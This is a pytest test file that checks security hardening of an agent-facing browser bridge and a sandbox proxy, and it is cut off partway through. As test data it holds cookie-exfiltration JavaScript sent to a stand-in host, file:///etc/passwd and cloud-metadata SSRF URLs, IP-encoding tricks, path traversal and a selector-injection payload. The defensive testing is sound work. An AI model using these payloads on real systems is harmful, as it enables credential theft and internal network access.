"""Input-validation hardening for agent-facing execution surfaces.

Covers four confirmed findings:
  - AWI scroll: client-supplied ``amount`` was interpolated into a JS
    expression executed via page.evaluate (script injection).
  - AWI navigate_to / create_session: any URL was accepted, including
    ``file://`` (host file read) and link-local/RFC1918 targets (SSRF).
  - AWI upload_file: any host file path could be uploaded to a remote page
    (arbitrary file exfiltration).
  - Behavioral sandbox HTTP proxy: the environment's ``network_access``
    flag was never enforced, and the URL was fetched unchecked (SSRF).

Plus the AWI DOM-bridge follow-ups: the URL guard fails closed when DNS
resolution fails, page-state extraction and action previews redact
credential values, caller text stays inside quoted selector literals, and
page.evaluate only runs fixed server-defined scripts.
"""

from __future__ import annotations

import asyncio
import json
import socket
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

from app.core import url_guard
from app.core.config import get_settings
from app.core.url_guard import check_outbound_url
from app.services import awi_playwright_bridge
from app.services.awi_playwright_bridge import (
    AWIPlaywrightBridge,
    BridgeSession,
    CommandType,
    DOMElement,
    PlaywrightCommand,
)
from app.services.behavioral_sandbox import BehavioralSandboxEngine


@pytest.fixture
def bridge():
    return AWIPlaywrightBridge()


@pytest.fixture
def session():
    return BridgeSession(session_id="test-session", current_url="https://example.com")


@pytest.fixture
def public_documentation_dns(monkeypatch):
    """Keep public-host assertions independent of local DNS interception."""

    async def resolve(_host):
        return [(None, None, None, None, ("93.184.216.34", 0))]

    monkeypatch.setattr(url_guard, "_resolve_host", resolve)


class TestOutboundUrlGuard:
    @pytest.mark.anyio
    @pytest.mark.parametrize(
        ("url", "reason"),
        [
            ("file:///etc/passwd", "scheme_not_allowed"),
            ("javascript:alert(1)", "scheme_not_allowed"),
            ("data:text/html,<script>1</script>", "scheme_not_allowed"),
            ("ftp://example.com/x", "scheme_not_allowed"),
            ("http://", "missing_host"),
            ("http://127.0.0.1:8000/admin", "private_address_blocked"),
            ("http://10.0.0.5/internal", "private_address_blocked"),
            ("http://192.168.1.1/", "private_address_blocked"),
            ("http://169.254.169.254/latest/meta-data/", "private_address_blocked"),
            ("http://[::1]:6379/", "private_address_blocked"),
            ("http://localhost:8080/", "private_host_blocked"),
            (
                "http://metadata.google.internal/computeMetadata/",
                "private_host_blocked",
            ),
            ("http://foo.internal/", "private_host_blocked"),
        ],
    )
    async def test_dangerous_targets_are_blocked(self, url, reason):
        assert await check_outbound_url(url) == reason

    @pytest.mark.anyio
    async def test_public_https_url_is_allowed(self, public_documentation_dns):
        assert await check_outbound_url("https://example.com/page") is None

    @pytest.mark.anyio
    @pytest.mark.parametrize(
        "url",
        [
            "http://2130706433/",  # decimal-encoded 127.0.0.1
            "http://0x7f000001/",  # hex-encoded 127.0.0.1
            "http://017700000001/",  # octal-encoded 127.0.0.1
            "http://0/",  # 0.0.0.0
            "http://evil.example.com@127.0.0.1/",  # userinfo confusion
            "http://[::ffff:169.254.169.254]/",  # ipv6-mapped metadata
        ],
    )
    async def test_ip_encoding_tricks_are_blocked(self, url):
        # These resolve to loopback/metadata despite not being dotted-quad
        # literals; the guard must still reject them.
        assert await check_outbound_url(url) == "private_address_blocked"

    @pytest.mark.anyio
    async def test_oversized_numeric_host_fails_closed(self):
        assert (
            await check_outbound_url(f"http://{'9' * 5000}/")
            == "private_address_blocked"
        )

    @pytest.mark.anyio
    @pytest.mark.parametrize(
        "url",
        [
            "http://[::169.254.169.254]/latest/meta-data/",
            "http://[::10.0.0.1]/",
            "http://[::127.0.0.1]/",
            "http://[64:ff9b::169.254.169.254]/",
            "http://[64:ff9b::10.0.0.1]/",
            "http://[64:ff9b::7f00:1]/",
            "http://[::ffff:0:169.254.169.254]/",
            "http://[::ffff:0:10.0.0.1]/",
            "http://[::ffff:0:7f00:1]/",
            "http://[fec0::1]/",
        ],
    )
    async def test_reserved_and_site_local_literals_are_blocked(self, monkeypatch, url):
        """Addresses the stdlib marks global must still be blocked.

        IPv4-compatible (::169.254.169.254), IPv4-translated
        (::ffff:0:169.254.169.254), and well-known NAT64 (64:ff9b::/96)
        are is_global, and stacks still deliver them to the embedded
        private IPv4, including link-local metadata. Deprecated site-local
        fec0::/10 is is_global too.
        """
        monkeypatch.setattr(get_settings(), "ALLOW_PRIVATE_NETWORK_TARGETS", False)
        assert await check_outbound_url(url) == "private_address_blocked"

    @pytest.mark.anyio
    @pytest.mark.parametrize(
        "url",
        [
            "http://2130706433/",
            "http://0x7f000001/",
            "http://0177.0.0.1/",
            "http://127.1/",
            "http://0/",
        ],
    )
    async def test_ambiguous_numeric_host_blocked_when_dns_is_public(
        self, monkeypatch, url
    ):
        """A numeric host libc may parse as IPv4 is blocked before DNS.

        ipaddress rejects these forms, so a guard that only resolves them
        accepts the URL when DNS returns a public address. Chromium and libc
        can still dial the embedded private address (127.0.0.1 for the
        examples above).
        """

        async def resolve(_host):
            return [(None, None, None, None, ("93.184.216.34", 0))]

        monkeypatch.setattr(get_settings(), "ALLOW_PRIVATE_NETWORK_TARGETS", False)
        monkeypatch.setattr(url_guard, "_resolve_host", resolve)
        assert await check_outbound_url(url) == "private_address_blocked"

    @pytest.mark.anyio
    @pytest.mark.parametrize(
        "address",
        [
            "::169.254.169.254",
            "64:ff9b::10.0.0.1",
            "fec0::1",
            "::10.0.0.1",
            "::ffff:0:169.254.169.254",
        ],
    )
    async def test_dns_to_reserved_or_site_local_is_blocked(self, monkeypatch, address):
        async def resolve(_host):
            return [
                (None, None, None, None, ("93.184.216.34", 0)),
                (None, None, None, None, (address, 0)),
            ]

        monkeypatch.setattr(get_settings(), "ALLOW_PRIVATE_NETWORK_TARGETS", False)
        monkeypatch.setattr(url_guard, "_resolve_host", resolve)
        assert (
            await check_outbound_url("https://partner.example/page")
            == "private_address_blocked"
        )

    @pytest.mark.anyio
    async def test_public_nat64_and_compatible_embeddings_stay_allowed(
        self, monkeypatch
    ):
        """DNS64 publishes public IPv4 inside 64:ff9b::/96. That stays allowed."""
        monkeypatch.setattr(get_settings(), "ALLOW_PRIVATE_NETWORK_TARGETS", False)

        async def resolve(_host):
            return [(None, None, None, None, ("64:ff9b::8.8.8.8", 0))]

        monkeypatch.setattr(url_guard, "_resolve_host", resolve)
        assert await check_outbound_url("https://[64:ff9b::8.8.8.8]/") is None
        assert await check_outbound_url("https://[::8.8.8.8]/") is None
        assert await check_outbound_url("https://[::ffff:0:8.8.8.8]/") is None
        assert await check_outbound_url("https://ipv4-only.example/") is None

    @pytest.mark.anyio
    async def test_userinfo_does_not_mask_a_public_host(self, public_documentation_dns):
        # Here the real host is the public one; the loopback string is only
        # userinfo and must not trigger a false block.
        assert await check_outbound_url("http://127.0.0.1@example.com/") is None

    @pytest.mark.anyio
    @pytest.mark.parametrize(
        "url",
        [
            "http://2130706433/",  # decimal 127.0.0.1
            "http://0x7f000001/",  # hex 127.0.0.1
            "http://0x7f.0.0.1/",  # dotted hex 127.0.0.1
            "http://0177.0.0.1/",  # octal 127.0.0.1
            "http://017700000001/",  # single octal word 127.0.0.1
            "http://127.1/",  # short form 127.0.0.1
            "http://0/",  # 0.0.0.0
        ],
    )
    async def test_legacy_ipv4_stays_blocked_when_dns_says_public(
        self, monkeypatch, url
    ):
        """Browsers parse these as addresses and never ask DNS.

        A resolver that answers every unknown name with a public address
        (common captive-portal and filter DNS) must not make the guard allow
        a host the browser will open as loopback or metadata.
        """

        async def resolve(_host):
            return [(None, None, None, None, ("8.8.8.8", 0))]

        monkeypatch.setattr(url_guard, "_resolve_host", resolve)
        assert await check_outbound_url(url) == "private_address_blocked"

    @pytest.mark.anyio
    async def test_public_legacy_ipv4_fails_closed_before_dns(self, monkeypatch):
        """Even a public address in ambiguous numeric form is refused before DNS."""

        dns_calls = []

        async def resolve(host):
            dns_calls.append(host)
            return [(None, None, None, None, ("127.0.0.1", 0))]

        monkeypatch.setattr(get_settings(), "ALLOW_PRIVATE_NETWORK_TARGETS", False)
        monkeypatch.setattr(url_guard, "_resolve_host", resolve)
        assert (
            await check_outbound_url("http://134744072/") == "private_address_blocked"
        )
        assert dns_calls == []

    @pytest.mark.anyio
    async def test_public_canonical_ipv4_ignores_hostile_dns(self, monkeypatch):
        """A canonical public literal stays pinned without consulting hostile DNS."""

        dns_calls = []

        async def resolve(host):
            dns_calls.append(host)
            return [(None, None, None, None, ("127.0.0.1", 0))]

        monkeypatch.setattr(get_settings(), "ALLOW_PRIVATE_NETWORK_TARGETS", False)
        monkeypatch.setattr(url_guard, "_resolve_host", resolve)
        assert await url_guard.pin_outbound_url("http://8.8.8.8/") == (
            None,
            ("8.8.8.8",),
        )
        assert dns_calls == []

    @pytest.mark.anyio
    @pytest.mark.parametrize(
        "error",
        [
            socket.gaierror(socket.EAI_NONAME, "Name or service not known"),
            UnicodeError("encoding with 'idna' codec failed (label too long)"),
        ],
    )
    async def test_unresolvable_hostname_fails_closed(self, monkeypatch, error):
        # The guard cannot vouch for a name it could not resolve: the browser
        # (or a later retry) may resolve it differently, e.g. to an intranet
        # address. Fail closed, as the upstream MCP URL guard already does.
        async def resolve(_host):
            raise error

        monkeypatch.setattr(url_guard, "_resolve_host", resolve)
        assert (
            await check_outbound_url("https://intranet-only.example/")
            == "dns_resolution_failed"
        )

    @pytest.mark.anyio
    async def test_unresolvable_navigation_target_is_blocked(
        self, monkeypatch, bridge, session
    ):
        async def resolve(_host):
            raise socket.gaierror(socket.EAI_NONAME, "Name or service not known")

        monkeypatch.setattr(url_guard, "_resolve_host", resolve)
        with pytest.raises(ValueError, match="dns_resolution_failed"):
            await bridge._handle_navigate_to(
                session, {"url": "https://intranet-only.example/"}
            )

    @pytest.mark.anyio
    async def test_private_target_escape_hatch_never_allows_file_scheme(
        self, monkeypatch
    ):
        monkeypatch.setattr(get_settings(), "ALLOW_PRIVATE_NETWORK_TARGETS", True)
        assert await check_outbound_url("http://127.0.0.1:8000/") is None
        assert await check_outbound_url("file:///etc/passwd") == "scheme_not_allowed"


class TestBrowserNavigationGuard:
    """The real browser must not fetch a target the URL guard rejected."""

    @pytest.mark.anyio
    async def test_goto_command_refuses_data_document(self, bridge):
        class Page:
            url = "about:blank"

            async def goto(self, url, **kwargs):
                pytest.fail("blocked data URL reached page.goto")

        session = BridgeSession(session_id="goto-data")
        session._page = Page()
        bridge._sessions[session.session_id] = session

        result = await bridge.execute_commands(
            session.session_id,
            [
                PlaywrightCommand(
                    command_type=CommandType.GOTO, target="data:text/html,hi"
                )
            ],
        )

        assert result.success is False
        assert "scheme_not_allowed" in (result.error or "")

    @pytest.mark.anyio
    async def test_goto_reports_the_url_the_page_landed_on(self, bridge):
        class Page:
            url = "https://93.184.216.34/landed"

            async def goto(self, url, **kwargs):
                self.url = "https://93.184.216.34/landed"

            async def title(self):
                return "Landed"

        session = BridgeSession(
            session_id="goto-url", current_url="https://93.184.216.34/start"
        )
        session._page = Page()
        bridge._sessions[session.session_id] = session

        result = await bridge.execute_commands(
            session.session_id,
            [
                PlaywrightCommand(
                    command_type=CommandType.GOTO,
                    target="https://93.184.216.34/start",
                )
            ],
        )

        assert result.success is True
        assert result.new_url == "https://93.184.216.34/landed"
        assert session.current_url == "https://93.184.216.34/landed"

    @pytest.mark.anyio
    async def test_goto_command_refuses_a_private_target(self, bridge):
        class Page:
            def __init__(self):
                self.urls = []
                self.url = "https://example.com/"

            async def goto(self, url, **kwargs):
                self.urls.append(url)
                self.url = url

            async def title(self):
                return "x"

        session = BridgeSession(
            session_id="goto-block", current_url="https://example.com/"
        )
        page = Page()
        session._page = page
        bridge._sessions[session.session_id] = session

        result = await bridge.execute_commands(
            session.session_id,
            [
                PlaywrightCommand(
                    command_type=CommandType.GOTO,
                    target="http://169.254.169.254/latest/meta-data/",
                )
            ],
        )

        assert result.success is False
        assert page.urls == []
        assert "private_address_blocked" in (result.error or "")

    @pytest.mark.anyio
    async def test_browser_context_blocks_a_private_redirect(self, bridge):
        class Context:
            def __init__(self):
                self.routes = []

            async def route(self, pattern, handler):
                self.routes.append((pattern, handler))

            async def new_page(self):
                return object()

        class Browser:
            def __init__(self):
                self.context = Context()

            async def new_context(self, **kwargs):
                return self.context

        class Route:
            def __init__(self, url):
                self.request = type("Req", (), {"url": url})()
                self.aborted = False
                self.continued = False

            async def abort(self, error_code="failed"):
                self.aborted = True

            async def continue_(self):
                self.continued = True

        browser = Browser()
        bridge._browser = browser
        session = BridgeSession(session_id="redir")
        await bridge._create_browser_context(session, None, None)

        assert browser.context.routes, "every browser request must be screened"
        _pattern, handler = browser.context.routes[0]
        blocked = Route("http://169.254.169.254/latest/meta-data/")
        await handler(blocked)
        assert blocked.aborted is True
        assert blocked.continued is False

        local = Route("about:blank")
        await handler(local)
        assert local.aborted is False
        assert local.continued is True

    @pytest.mark.anyio
    async def test_browser_route_guard_failure_aborts(self, bridge, monkeypatch):
        class Route:
            request = type("Req", (), {"url": "https://example.com/"})()

            def __init__(self):
                self.aborted = False
                self.continued = False

            async def abort(self, error_code="failed"):
                self.aborted = True

            async def continue_(self):
                self.continued = True

        async def fail_guard(_url):
            raise RuntimeError("guard failure")

        monkeypatch.setattr(
            awi_playwright_bridge, "browser_request_block_reason", fail_guard
        )
        failed = Route()
        await bridge._guard_browser_route(failed)
        assert failed.aborted is True
        assert failed.continued is False

    @pytest.mark.anyio
    async def test_child_frame_request_continues_for_cdp_redirect_guard(
        self, bridge, monkeypatch
    ):
        allowed_url = "https://93.184.216.34/iframe"

        class Request:
            url = allowed_url

        class Route:
            request = Request()

            def __init__(self):
                self.continued = False
                self.aborted = False

            async def continue_(self):
                self.continued = True

            async def abort(self, _error_code):
                self.aborted = True

        original_guard = awi_playwright_bridge.browser_request_block_reason

        async def allow_test_entry(url):
            if url == allowed_url:
                return None
            return await original_guard(url)

        monkeypatch.setattr(
            awi_playwright_bridge, "browser_request_block_reason", allow_test_entry
        )
        route = Route()
        await bridge._guard_browser_route(route)
        assert route.continued is True
        assert route.aborted is False

    @pytest.mark.anyio
    async def test_chromium_refuses_redirect_to_blocked_host(self, bridge, monkeypatch):
        playwright_api = pytest.importorskip("playwright.async_api")
        requested_paths = []

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self):
                requested_paths.append(self.path)
                if self.path in {"/entry", "/entry-chain", "/allowed-hop"}:
                    self.send_response(302)
                    self.send_header(
                        "Location",
                        (
                            "/allowed-hop"
                            if self.path == "/entry-chain"
                            else f"http://127.0.0.1:{self.server.server_port}/blocked"
                        ),
                    )
                else:
                    self.send_response(200)
                self.end_headers()

            def log_message(self, *_args):
                pass

        server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        entry_url = f"http://localhost:{server.server_port}/entry"
        chain_url = f"http://localhost:{server.server_port}/entry-chain"
        hop_url = f"http://localhost:{server.server_port}/allowed-hop"
        plain_url = f"http://localhost:{server.server_port}/plain"
        original_guard = awi_playwright_bridge.browser_request_block_reason

        async def allow_test_entry(url):
            if url in {entry_url, chain_url, hop_url, plain_url}:
                return None
            return await original_guard(url)

        monkeypatch.setattr(
            awi_playwright_bridge, "browser_request_block_reason", allow_test_entry
        )
        try:
            async with playwright_api.async_playwright() as playwright:
                if not Path(playwright.chromium.executable_path).exists():
                    pytest.skip("Chromium is not installed")
                browser = await playwright.chromium.launch(headless=True)
                try:
                    bridge._browser = browser
                    bridge._playwright_initialized = True
                    session = BridgeSession(session_id="real-redirect")
                    await bridge._create_browser_context(session, None, None)
                    response = await session._page.goto(plain_url, timeout=5000)
                    assert response.status == 200
                    with pytest.raises(playwright_api.Error):
                        await session._page.goto(entry_url, timeout=5000)
                    with pytest.raises(playwright_api.Error):
                        await session._page.goto(chain_url, timeout=5000)
                    assert requested_paths == [
                        "/plain",
                        "/entry",
                        "/entry-chain",
                        "/allowed-hop",
                    ]
                finally:
                    await browser.close()
        finally:
            server.shutdown()
            server.server_close()
            thread.join(timeout=2)

    @pytest.mark.anyio
    async def test_chromium_refuses_cross_site_iframe_redirect_to_blocked_host(
        self, bridge, monkeypatch
    ):
        playwright_api = pytest.importorskip("playwright.async_api")
        requested_paths = []

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self):
                requested_paths.append(self.path)
                if self.path == "/iframe":
                    self.send_response(302)
                    self.send_header("Location", "/blocked")
                    self.end_headers()
                    return
                self.send_response(200)
                self.end_headers()
                if self.path == "/parent":
                    self.wfile.write(f'<iframe src="{iframe_url}"></iframe>'.encode())

            def log_message(self, *_args):
                pass

        server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        parent_url = f"http://localhost:{server.server_port}/parent"
        iframe_url = f"http://127.0.0.1:{server.server_port}/iframe"
        original_guard = awi_playwright_bridge.browser_request_block_reason

        async def allow_test_entry(url):
            if url in {parent_url, iframe_url}:
                return None
            return await original_guard(url)

        monkeypatch.setattr(
            awi_playwright_bridge, "browser_request_block_reason", allow_test_entry
        )
        try:
            async with playwright_api.async_playwright() as playwright:
                if not Path(playwright.chromium.executable_path).exists():
                    pytest.skip("Chromium is not installed")
                browser = await playwright.chromium.launch(
                    headless=True, args=["--site-per-process"]
                )
                try:
                    bridge._browser = browser
                    bridge._playwright_initialized = True
                    session = BridgeSession(session_id="iframe-redirect")
                    await bridge._create_browser_context(session, None, None)
                    response = await session._page.goto(parent_url, timeout=5000)
                    assert response.status == 200
                    assert "/iframe" in requested_paths
                    assert "/blocked" not in requested_paths
                finally:
                    await browser.close()
        finally:
            server.shutdown()
            server.server_close()
            thread.join(timeout=2)

    @pytest.mark.anyio
    async def test_chromium_follows_allowed_redirects(self, bridge, monkeypatch):
        playwright_api = pytest.importorskip("playwright.async_api")
        requested_paths = []

        class FirstHandler(BaseHTTPRequestHandler):
            def do_GET(self):
                requested_paths.append(("first", self.path))
                if self.path == "/entry":
                    self.send_response(302)
                    self.send_header("Location", second_url)
                else:
                    self.send_response(200)
                self.end_headers()
                if self.path == "/landed":
                    self.wfile.write(b"allowed destination")

            def log_message(self, *_args):
                pass

        class SecondHandler(BaseHTTPRequestHandler):
            def do_GET(self):
                requested_paths.append(("second", self.path))
                self.send_response(302)
                self.send_header("Location", landing_url)
                self.end_headers()

            def log_message(self, *_args):
                pass

        first = ThreadingHTTPServer(("127.0.0.1", 0), FirstHandler)
        second = ThreadingHTTPServer(("127.0.0.1", 0), SecondHandler)
        threads = [
            threading.Thread(target=server.serve_forever, daemon=True)
            for server in (first, second)
        ]
        for thread in threads:
            thread.start()
        entry_url = f"http://localhost:{first.server_port}/entry"
        second_url = f"http://localhost:{second.server_port}/hop"
        landing_url = f"http://localhost:{first.server_port}/landed"
        original_guard = awi_playwright_bridge.browser_request_block_reason

        async def allow_test_urls(url):
            if url in {entry_url, second_url, landing_url}:
                return None
            return await original_guard(url)

        monkeypatch.setattr(
            awi_playwright_bridge, "browser_request_block_reason", allow_test_urls
        )
        try:
            async with playwright_api.async_playwright() as playwright:
                if not Path(playwright.chromium.executable_path).exists():
                    pytest.skip("Chromium is not installed")
                browser = await playwright.chromium.launch(headless=True)
                try:
                    bridge._browser = browser
                    bridge._playwright_initialized = True
                    session = BridgeSession(session_id="allowed-redirect")
                    await bridge._create_browser_context(session, None, None)
                    response = await session._page.goto(entry_url, timeout=5000)
                    assert response.status == 200
                    assert session._page.url == landing_url
                    assert await session._page.locator("body").inner_text() == (
                        "allowed destination"
                    )
                    assert requested_paths == [
                        ("first", "/entry"),
                        ("second", "/hop"),
                        ("first", "/landed"),
                    ]
                finally:
                    await browser.close()
        finally:
            for server in (first, second):
                server.shutdown()
                server.server_close()
            for thread in threads:
                thread.join(timeout=2)

    @pytest.mark.anyio
    async def test_chromium_refuses_websocket_connection(self, bridge):
        playwright_api = pytest.importorskip("playwright.async_api")
        connections = []

        async def connected(reader, writer):
            connections.append(True)
            writer.close()
            await writer.wait_closed()

        server = await asyncio.start_server(connected, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        try:
            async with playwright_api.async_playwright() as playwright:
                if not Path(playwright.chromium.executable_path).exists():
                    pytest.skip("Chromium is not installed")
                browser = await playwright.chromium.launch(headless=True)
                try:
                    bridge._browser = browser
                    bridge._playwright_initialized = True
                    session = BridgeSession(session_id="real-websocket")
                    await bridge._create_browser_context(session, None, None)
                    result = await asyncio.wait_for(
                        session._page.evaluate(
                            "url => new Promise(resolve => {"
                            "const socket = new WebSocket(url);"
                            "socket.onopen = () => resolve('open');"
                            "socket.onerror = () => resolve('error');"
                            "socket.onclose = () => resolve('closed');"
                            "})",
                            f"ws://127.0.0.1:{port}/socket",
                        ),
                        timeout=5,
                    )
                    assert result in {"error", "closed"}
                    assert connections == []
                finally:
                    await browser.close()
        finally:
            server.close()
            await server.wait_closed()


class TestAWIScrollInjection:
    @pytest.mark.anyio
    async def test_non_numeric_scroll_amount_is_rejected(self, bridge, session):
        with pytest.raises(ValueError, match="integer"):
            await bridge._handle_scroll(
                session,
                {
                    "amount": "300); fetch('https://evil.example', "
                    "{method:'POST', body: document.cookie}); (0"
                },
            )

    @pytest.mark.anyio
    async def test_numeric_scroll_amount_still_works(self, bridge, session):
        commands = await bridge._handle_scroll(session, {"amount": "250"})
        assert commands[0].target == "window.scrollBy(0, 250)"

    @pytest.mark.anyio
    async def test_scroll_amount_is_clamped(self, bridge, session):
        commands = await bridge._handle_scroll(session, {"amount": 10**9})
        assert commands[0].target == "window.scrollBy(0, 20000)"


class TestAWINavigationGuard:
    @pytest.mark.anyio
    @pytest.mark.parametrize(
        "url",
        [
            "file:///etc/passwd",
            "http://169.254.169.254/latest/meta-data/",
            "http://localhost:8080/",
        ],
    )
    async def test_navigate_to_blocks_dangerous_urls(self, bridge, session, url):
        with pytest.raises(ValueError, match="navigation blocked"):
            await bridge._handle_navigate_to(session, {"url": url})

    @pytest.mark.anyio
    async def test_navigate_to_allows_public_url(
        self, bridge, session, public_documentation_dns
    ):
        commands = await bridge._handle_navigate_to(
            session, {"url": "https://example.com/products"}
        )
        assert commands[0].target == "https://example.com/products"

    @pytest.mark.anyio
    async def test_create_session_blocks_file_scheme(self, bridge):
        with pytest.raises(ValueError, match="navigation blocked"):
            await bridge.create_session("file:///etc/passwd")


class TestAWIUploadConfinement:
    def test_uploads_disabled_without_configured_dir(self, monkeypatch):
        monkeypatch.setattr(get_settings(), "AWI_UPLOAD_DIR", "")
        with pytest.raises(ValueError, match="disabled"):
            AWIPlaywrightBridge._confine_upload_path("report.pdf")

    def test_absolute_host_path_outside_root_is_blocked(self, monkeypatch, tmp_path):
        monkeypatch.setattr(get_settings(), "AWI_UPLOAD_DIR", str(tmp_path))
        with pytest.raises(ValueError, match="escapes"):
            AWIPlaywrightBridge._confine_upload_path("/etc/passwd")

    def test_traversal_out_of_root_is_blocked(self, monkeypatch, tmp_path):
        monkeypatch.setattr(get_settings(), "AWI_UPLOAD_DIR", str(tmp_path))
        with pytest.raises(ValueError, match="escapes"):
            AWIPlaywrightBridge._confine_upload_path("../../etc/passwd")

    def test_staged_file_inside_root_is_allowed(self, monkeypatch, tmp_path):
        monkeypatch.setattr(get_settings(), "AWI_UPLOAD_DIR", str(tmp_path))
        resolved = AWIPlaywrightBridge._confine_upload_path("docs/report.pdf")
        assert resolved == str(tmp_path / "docs" / "report.pdf")


class _RecordingPage:
    """Fake Playwright page that records selector and evaluate traffic."""

    url = "https://example.com/login"

    def __init__(self, inputs=None):
        self.selectors: list[str] = []
        self.evaluations: list[tuple] = []
        self._inputs = inputs or []

    async def query_selector_all(self, selector):
        self.selectors.append(selector)
        return []

    async def evaluate(self, expression, arg=None):
        self.evaluations.append((expression, arg))
        if "document.querySelectorAll('input, textarea, select')" in expression:
            return [dict(item) for item in self._inputs]
        return []

    async def wait_for_selector(self, selector, timeout=None):
        return None

    async def title(self):
        return "Login"


def _top_level_chain_operators(selector: str) -> int:
    """Count Playwright ``>>`` engine-chain operators outside quoted strings.

    Mirrors Playwright's selector splitter: a backslash escapes the next
    character, and a double quote, single quote or backtick opens a quoted run.
    """
    count = 0
    quote = None
    index = 0
    while index < len(selector):
        char = selector[index]
        if char == "\\" and index + 1 < len(selector):
            index += 2
        elif char == quote:
            quote = None
            index += 1
        elif quote is None and char in "\"'`":
            quote = char
            index += 1
        elif quote is None and selector.startswith(">>", index):
            count += 1
            index += 2
        else:
            index += 1
    return count


@pytest.mark.proof
class TestAWIStateExtractionRedaction:
    """Page-state extraction must never hand credential values to callers."""

    SECRETS = ("hunter2", "csrf-secret-value", "918273", "pwd-in-text-field")

    INPUTS = [
        {"name": "pw", "id": "pw", "type": "password", "value": "hunter2"},
        {"name": "q", "id": "q", "type": "text", "value": "laptop"},
        {
            "name": "csrf_token",
            "id": "",
            "type": "hidden",
            "value": "csrf-secret-value",
        },
        {
            "name": "code",
            "id": "code",
            "type": "text",
            "autocomplete": "one-time-code",
            "value": "918273",
        },
        {"name": "user_pwd", "id": "", "type": "text", "value": "pwd-in-text-field"},
        {"name": "empty_pw", "id": "", "type": "password", "value": ""},
    ]

    @pytest.mark.anyio
    async def test_get_inputs_redacts_credential_values(self, bridge, session):
        session._page = _RecordingPage(self.INPUTS)

        inputs = await bridge._get_inputs(session)

        serialized = json.dumps(inputs)
        for secret in self.SECRETS:
            assert secret not in serialized
        by_name = {item["name"]: item for item in inputs}
        # Non-credential values still flow so agents can read form state.
        assert by_name["q"]["value"] == "laptop"
        # The field stays visible, and a filled one is marked as filled.
        assert by_name["pw"]["value"] == "[REDACTED]"
        assert by_name["empty_pw"]["value"] == ""

    @pytest.mark.anyio
    async def test_json_structure_state_never_contains_password(self, bridge, session):
        session._page = _RecordingPage(self.INPUTS)
        bridge._sessions[session.session_id] = session

        state = await bridge.extract_state_representation(
            session.session_id, representation_type="json_structure"
        )

        serialized = json.dumps(state)
        for secret in self.SECRETS:
            assert secret not in serialized
        assert "laptop" in serialized

    @pytest.fixture
    def login_page_elements(self, monkeypatch, bridge):
        selectors = {
            "email_input": ("#email", {"type": "email"}),
            "password_input": ("#password", {"type": "password"}),
            "login_button": ("#login", {"type": "submit"}),
        }

        async def find(_session, semantic_type):
            if semantic_type not in selectors:
                return None
            css, attributes = selectors[semantic_type]
            return DOMElement(
                tag="input",
                text_content="",
                attributes=attributes,
                xpath="",
                css_selector=css,
            )

        monkeypatch.setattr(bridge, "_find_semantic_element", find)

    @pytest.mark.anyio
    async def test_login_preview_does_not_echo_password(
        self, bridge, session, login_page_elements
    ):
        bridge._sessions[session.session_id] = session
        params = {"email": "agent@example.com", "password": "hunter2"}

        preview = await bridge.preview_action(session.session_id, "login", params)

        serialized = json.dumps(preview)
        assert "hunter2" not in serialized
        assert "agent@example.com" in serialized
        # Execution still receives the real secret: only the echo is redacted.
        commands = await bridge.translate_action(session.session_id, "login", params)
        assert any(
            c.command_type == CommandType.FILL and c.value == "hunter2"
            for c in commands
        )

    @pytest.mark.anyio
    async def test_fill_form_preview_does_not_echo_password(
        self, bridge, session, login_page_elements
    ):
        bridge._sessions[session.session_id] = session

        preview = await bridge.preview_action(
            session.session_id,
            "fill_form",
            {"data": {"password": "hunter2", "email": "agent@example.com"}},
        )

        serialized = json.dumps(preview)
        assert "hunter2" not in serialized
        assert "agent@example.com" in serialized

    @pytest.mark.anyio
    async def test_fill_field_preview_redacts_only_credential_targets(
        self, bridge, session
    ):
        bridge._sessions[session.session_id] = session

        secret = await bridge.preview_action(
            session.session_id,
            "fill_field",
            {"selector": "input[type=password]", "value": "hunter2"},
        )
        plain = await bridge.preview_action(
            session.session_id,
            "fill_field",
            {"selector": "#q", "value": "laptop"},
        )

        assert "hunter2" not in json.dumps(secret)
        assert plain["commands"][0]["value"] == "laptop"


@pytest.mark.proof
class TestAWISelectorLiteralEscaping:
    """Caller text must stay inside one quoted selector literal."""

    PAYLOAD = 'a" >> xpath=//input[@type="password"]'

    @pytest.mark.anyio
    @pytest.mark.parametrize(
        "finder",
        ["_find_element_by_text", "_find_element_by_label", "_find_element_by_name"],
    )
    async def test_quote_breakout_cannot_chain_selector_engines(
        self, bridge, session, finder
    ):
        page = _RecordingPage()
        session._page = page

        await getattr(bridge, finder)(session, self.PAYLOAD)

        assert page.selectors
        for selector in page.selectors:
            assert _top_level_chain_operators(selector) == 0, selector
            assert self.PAYLOAD not in selector, selector

    @pytest.mark.anyio
    @pytest.mark.parametrize("text", ["Sign in", "×"])
    async def test_plain_text_lookup_keeps_working(self, bridge, session, text):
        page = _RecordingPage()
        session._page = page

        await bridge._find_element_by_text(session, text)

        assert f'text="{text}"' in page.selectors
        assert f'button:has-text("{text}")' in page.selectors


@pytest.mark.proof
class TestAWIEvaluateSink:
    """page.evaluate must only ever run fixed, server-defined scripts."""

    @pytest.mark.anyio
    @pytest.mark.parametrize(
        "target",
        [
            "fetch('https://evil.example', {method: 'POST', body: document.cookie})",
            "window.scrollBy(0, 1); fetch('https://evil.example')",
            "window.scrollBy(0, 99999999)",
        ],
    )
    async def test_arbitrary_evaluate_command_is_refused(self, bridge, session, target):
        page = _RecordingPage()
        session._page = page

        with pytest.raises(ValueError, match="not permitted"):
            await bridge._execute_single_command(
                session,
                PlaywrightCommand(command_type=CommandType.EVALUATE, target=target),
            )
        assert page.evaluations == []

    @pytest.mark.anyio
    async def test_execute_commands_reports_refused_evaluate(self, bridge, session):
        page = _RecordingPage()
        session._page = page
        bridge._sessions[session.session_id] = session

        result = await bridge.execute_commands(
            session.session_id,
            [
                PlaywrightCommand(
                    command_type=CommandType.EVALUATE,
                    target="document.cookie",
                )
            ],
        )

        assert result.success is False
        assert result.commands_executed == 0
        assert "not permitted" in (result.error or "")
        assert page.evaluations == []

    @pytest.mark.anyio
    @pytest.mark.parametrize(
        ("direction", "amount", "expected"),
        [
            ("up", 300, "window.scrollBy(0, -300)"),
